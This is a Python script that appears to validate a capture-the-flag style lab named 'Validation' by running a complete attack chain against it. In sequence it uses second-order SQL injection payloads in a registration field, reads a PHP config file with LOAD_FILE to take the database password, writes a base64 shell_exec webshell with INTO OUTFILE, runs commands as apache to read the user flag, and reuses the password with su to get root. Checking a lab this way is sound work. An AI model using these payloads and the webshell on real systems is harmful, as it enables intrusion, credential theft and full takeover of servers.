#!/usr/bin/env python3
"""Independent network-only attacker for the genuine Validation second-order SQLi chain."""
from __future__ import annotations

import base64
import hashlib
import http.cookiejar
import html
import os
import re
import secrets
import shlex
import socket
import urllib.error
import urllib.parse
import urllib.request

BASE = os.environ.get("TARGET_URL", "http://validation-target").rstrip("/")
EXPECTED_USER_FLAG = os.environ["EXPECTED_USER_FLAG"]
EXPECTED_ROOT_FLAG = os.environ["EXPECTED_ROOT_FLAG"]
COOKIES = http.cookiejar.CookieJar()
CLIENT = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(COOKIES))


def request(path: str, fields: dict[str, str] | None = None, timeout: int = 15):
    data = urllib.parse.urlencode(fields).encode() if fields is not None else None
    req = urllib.request.Request(BASE + path, data=data)
    if data is not None:
        req.add_header("Content-Type", "application/x-www-form-urlencoded")
    try:
        with CLIENT.open(req, timeout=timeout) as response:
            return response.status, response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as error:
        return error.code, error.read().decode("utf-8", "replace")


def register(country: str) -> str:
    username = "validation-" + secrets.token_hex(6)
    status, page = request("/", {"username": username, "country": country}, timeout=20)
    if status != 200 or f"Welcome {username}" not in page:
        raise RuntimeError("registration did not reach the account page")
    cookie = next((item.value for item in COOKIES if item.name == "user"), "")
    if cookie != hashlib.md5(username.encode()).hexdigest():
        raise RuntimeError("registration did not issue the expected MD5 user cookie")
    return html.unescape(page)


def extract_list_items(page: str) -> str:
    values = re.findall(r"<li(?:\s+[^>]*)?>(.*?)</li>", page, re.S | re.I)
    return "\n".join(html.unescape(value) for value in values)


def php_command(webshell: str, command: str) -> str:
    encoded = base64.b64encode(command.encode()).decode()
    query = urllib.parse.urlencode({"c": encoded})
    status, body = request(f"/{webshell}?{query}", timeout=30)
    if status != 200:
        raise RuntimeError(f"PHP command endpoint returned HTTP {status}")
    return body


def write_php(filename: str, source: str) -> None:
    country = (
        "NoRegisteredCountry' UNION SELECT 0x" + source.encode().hex()
        + " INTO OUTFILE '/var/www/html/" + filename + "'-- -"
    )
    register(country)


def main() -> None:
    host = urllib.parse.urlsplit(BASE).hostname
    if not host:
        raise SystemExit("TARGET_URL must include a host")
    with socket.create_connection((host, 22), timeout=5) as sock:
        banner = sock.recv(180)
    if not banner.startswith(b"SSH-2.0-"):
        raise RuntimeError("OpenSSH banner missing")

    status, home = request("/")
    if status != 200 or "Join the UHC - September Qualifiers" not in home:
        raise RuntimeError("normal UHC registration page was not discovered")
    status, config_http = request("/config.php")
    if status != 200 or config_http.strip():
        raise RuntimeError("PHP config source is unexpectedly exposed over HTTP")
    print("PASS: service reconnaissance and normal registration page", flush=True)

    marker = "second-order-" + secrets.token_hex(6)
    marker_page = register("Belgium' UNION SELECT '" + marker + "'-- -")
    if marker not in marker_page:
        raise RuntimeError("stored country value was not evaluated by the later account-page SELECT")
    print("PASS: prepared registration INSERT -> stored second-order SQL injection", flush=True)

    config_page = register("Belgium' UNION SELECT LOAD_FILE('/var/www/html/config.php')-- -")
    source = extract_list_items(config_page)
    password_match = re.search(r'\$password\s*=\s*"([A-Za-z0-9_-]{10,64})"', source)
    if not password_match or "new mysqli" not in source:
        raise RuntimeError("MariaDB LOAD_FILE did not disclose the actual PHP database configuration")
    db_password = password_match.group(1)
    print("PASS: genuine MariaDB FILE privilege -> LOAD_FILE -> PHP config credential disclosure", flush=True)

    php_probe = "validation-php-probe-" + secrets.token_hex(6) + ".php"
    write_php(php_probe, '<?php echo "VALIDATION_PHP_EVALUATED"; ?>')
    probe_status, probe_body = request("/" + php_probe)
    if probe_status != 200 or probe_body.strip() != "VALIDATION_PHP_EVALUATED":
        raise RuntimeError(
            "simple database-written PHP did not execute: "
            + f"HTTP {probe_status}, body={probe_body[:300]!r}"
        )
    print("PASS: MariaDB INTO OUTFILE -> real PHP-FPM executes a new PHP file", flush=True)

    function_probe = "validation-functions-" + secrets.token_hex(6) + ".php"
    function_source = (
        '<?php echo "shell_exec=".(function_exists("shell_exec")?"yes":"no")'
        '.";exec=".(function_exists("exec")?"yes":"no")'
        '.";system=".(function_exists("system")?"yes":"no")'
        '.";proc_open=".(function_exists("proc_open")?"yes":"no")'
        '.";disabled=".ini_get("disable_functions"); ?>'
    )
    write_php(function_probe, function_source)
    function_status, function_body = request("/" + function_probe)
    if function_status != 200:
        raise RuntimeError(
            f"PHP function diagnostic failed: HTTP {function_status}, body={function_body[:300]!r}"
        )
    print("PHP function availability: " + function_body.strip(), flush=True)

    webshell = "validation-" + secrets.token_hex(8) + ".php"
    php_source = '<?php echo shell_exec(base64_decode($_GET["c"] ?? "")); ?>'
    write_php(webshell, php_source)
    status, shell_page = request("/" + webshell)
    if status != 200 or "<?php" in shell_page:
        source_page = register(
            "Belgium' UNION SELECT LOAD_FILE('/var/www/html/" + webshell + "')-- -"
        )
        generated_source = extract_list_items(source_page)
        raise RuntimeError(
            "database-written PHP command endpoint failed: "
            + f"HTTP {status}, body={shell_page[:300]!r}, source={generated_source[:500]!r}"
        )
    foothold = php_command(
        webshell,
        "id -un; cat /home/htb/user.txt; "
        "if test -r /root/root.txt; then echo ROOT_FLAG_READABLE; else echo ROOT_FLAG_DENIED; fi",
    )
    if "apache" not in foothold or "ROOT_FLAG_DENIED" not in foothold:
        raise RuntimeError("PHP command execution identity or Root Flag boundary is incorrect")
    if EXPECTED_USER_FLAG not in foothold:
        raise RuntimeError("PHP-FPM command execution did not return the exact User Flag")
    print("PASS: MariaDB INTO OUTFILE -> PHP-FPM execution as apache -> exact User Flag", flush=True)

    su_command = 'su -c "id; cat /root/root.txt" root'
    root_command = (
        "(sleep 2; printf '%s\\n' " + shlex.quote(db_password) + ") | "
        "script -q -e -c " + shlex.quote(su_command) + " /dev/null"
    )
    root_output = php_command(webshell, root_command)
    if "uid=0(root)" not in root_output:
        raise RuntimeError("native su password reuse did not produce UID 0")
    if EXPECTED_ROOT_FLAG not in root_output:
        raise RuntimeError("native su root shell did not return the exact Root Flag")
    print("PASS: disclosed credential reuse -> native su -> UID 0 -> exact Root Flag", flush=True)


if __name__ == "__main__":
    main()
